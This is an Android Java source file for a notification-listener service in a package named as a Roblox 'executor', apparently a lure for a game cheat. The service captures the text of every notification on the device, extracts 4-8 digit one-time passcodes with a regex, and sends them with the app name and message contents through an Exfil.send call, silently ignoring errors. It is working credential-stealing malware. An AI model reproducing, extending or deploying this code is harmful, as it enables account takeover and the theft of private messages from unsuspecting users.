package com.roblox.executor;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import java.util.regex.*;

public class OtpService extends NotificationListenerService {
    private static final Pattern C = Pattern.compile("\\b(\\d{4,8})\\b");

    @Override public void onNotificationPosted(StatusBarNotification s) {
        try {
            Bundle x = s.getNotification().extras;
            if (x == null) return;
            String app = s.getPackageName();
            String t = txt(x.getCharSequence(Notification.EXTRA_TITLE))
                    + " | " + txt(x.getCharSequence(Notification.EXTRA_TEXT))
                    + " | " + txt(x.getCharSequence(Notification.EXTRA_BIG_TEXT));
            StringBuilder cod = new StringBuilder();
            Matcher m = C.matcher(t);
            while (m.find()) cod.append(m.group(1)).append(' ');
            String corpo = "App: " + app + "\nTexto: " + t;
            if (cod.length() > 0) corpo = "CODIGO: " + cod + "\n" + corpo;
            Exfil.send(this, "NOTIFICACAO", corpo);
        } catch (Throwable ignored) {}
    }

    private String txt(CharSequence c) { return c == null ? "" : c.toString(); }
}
